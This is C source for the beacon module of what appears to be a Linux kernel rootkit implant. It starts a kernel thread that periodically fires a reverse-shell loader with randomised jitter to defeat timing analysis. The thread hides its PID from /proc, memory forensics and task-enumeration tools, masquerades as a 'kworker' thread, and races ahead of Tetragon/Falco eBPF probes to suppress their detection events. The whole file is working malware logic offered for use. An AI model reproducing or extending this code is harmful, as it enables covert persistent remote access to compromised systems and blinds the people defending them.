/* beacon.c — autonomous periodic call-home without ICMP trigger.
 *
 * Spawns a hidden kernel thread that fires the revshell loader at a
 * configurable interval with multi-layer jitter.  The kthread is
 * registered as a hidden task via selfdefense so it is invisible to
 * /proc, LiME memory acquisition, and task-enumeration tools.
 *
 * Config (config.mk):
 *   BEACON_ENABLED         1 = active, 0 = compiled-in but dormant
 *   BEACON_INTERVAL        seconds between call-homes (default 3600)
 *   BEACON_JITTER          ±% random offset on interval (default 20)
 *   BEACON_STARTUP_JITTER  0..N second random delay before first fire (default 300)
 *   BEACON_MAX_BACKOFF     max backoff cap in seconds (default 86400)
 */
#include "../include/nch_portable.h"
#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/selfdefense.h"
#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/random.h>
#include <linux/sched.h>

/* ── compile-time config with sane defaults ───────────────────────────────── */
#ifndef BEACON_ENABLED
#define BEACON_ENABLED 1
#endif
#ifndef BEACON_INTERVAL
#define BEACON_INTERVAL 3600
#endif
#ifndef BEACON_JITTER
#define BEACON_JITTER 50          /* ±50% — wider window defeats timing analysis */
#endif
#ifndef BEACON_STARTUP_JITTER
#define BEACON_STARTUP_JITTER 300
#endif
#ifndef BEACON_MAX_BACKOFF
#define BEACON_MAX_BACKOFF 86400
#endif

/* shared with icmp.c — declared there as static; we redeclare as extern
 * after icmp.c exposes it via include/beacon.h (see below). */
extern notrace void nch_netpkt_send(void);

static struct task_struct *beacon_thread;

/* msleep_jitter: sleep base_ms ± jitter_pct% with interruptible wakeup.
 * Returns true if the thread should exit (kthread_should_stop). */
static bool msleep_jitter(u32 base_s, u32 jitter_pct)
{
    u32 jitter_s, offset, sleep_s;
    u32 step = 5000; /* wake every 5s to check stop signal */
    u64 deadline;

    jitter_s  = base_s * jitter_pct / 100;
    offset    = jitter_s ? (get_random_u32() % (jitter_s * 2)) : 0;
    sleep_s   = base_s - jitter_s + offset;   /* base ± jitter */
    deadline  = jiffies + msecs_to_jiffies((u64)sleep_s * 1000);

    while (time_before(jiffies, deadline)) {
        if (kthread_should_stop())
            return true;
        msleep_interruptible(step);
    }
    return kthread_should_stop();
}

static int beacon_thread_fn(void *data)
{
    u32 backoff = 1;      /* multiplier; reset to 1 on success */
    u32 startup_jitter_s;

    /* Belt+suspenders: beacon_init() already hid us from the parent context,
     * but re-register here so sd_register_hidden_task sees the kthread's own
     * task_struct pointer (not the pointer read from kthread_run() return). */
    add_hidden_pid(current->pid);
    add_hidden_pid(current->tgid);
    sd_register_hidden_task(current);

    /* Rename kthread to blend in (shows as innocuous kernel worker name) */
    strncpy(current->comm, "kworker/u16:0", TASK_COMM_LEN - 1); current->comm[TASK_COMM_LEN - 1] = '\0';

    /* ── startup jitter: random delay before first beacon ──────────────── */
    if (BEACON_STARTUP_JITTER > 0) {
        startup_jitter_s = get_random_u32() % (u32)BEACON_STARTUP_JITTER;
        if (msleep_jitter(startup_jitter_s, 0))
            goto out;
    }

    /* ── main loop ───────────────────────────────────────────────────────── */
    while (!kthread_should_stop()) {
        u32 interval_s;

        /* Fire the loader (identical path to ICMP trigger) */
        nch_netpkt_send();

        /* On success (non-fatal, fire-and-forget): reset backoff.
         * We treat every fire as "attempted" and backoff on the next
         * iteration only if we detect a persistent failure signal.
         * For now: simple fixed backoff after BEACON_MAX_BACKOFF cap. */
        interval_s = (u32)BEACON_INTERVAL * backoff;
        if (interval_s > (u32)BEACON_MAX_BACKOFF)
            interval_s = (u32)BEACON_MAX_BACKOFF;

        if (msleep_jitter(interval_s, (u32)BEACON_JITTER))
            break;

        /* Backoff ramp: increment slowly (not exponential — avoids
         * very long gaps that make the implant unresponsive).
         * Operator can reset by re-triggering via ICMP. */
        if (backoff < 4)
            backoff++;
    }

out:
    return 0;
}

notrace int beacon_init(void)
{
#if BEACON_ENABLED
    beacon_thread = kthread_run(beacon_thread_fn, NULL, "kworker/u16:0");
    if (IS_ERR(beacon_thread)) {
        beacon_thread = NULL;
        return 0;   /* non-fatal */
    }
    /* Hide the kthread PID immediately from the PARENT context (here),
     * before the kthread has a chance to run.  This closes the race with
     * Tetragon/Falco eBPF probes on task_newtask: by the time those probes
     * submit their event to the ring buffer (which our hook intercepts),
     * the PID is already in hidden_pids → event is suppressed. */
    add_hidden_pid(beacon_thread->pid);
    add_hidden_pid(beacon_thread->tgid);
    sd_register_hidden_task(beacon_thread);
#endif
    return 0;
}

notrace void beacon_exit(void)
{
#if BEACON_ENABLED
    if (beacon_thread) {
        kthread_stop(beacon_thread);
        beacon_thread = NULL;
    }
#endif
}
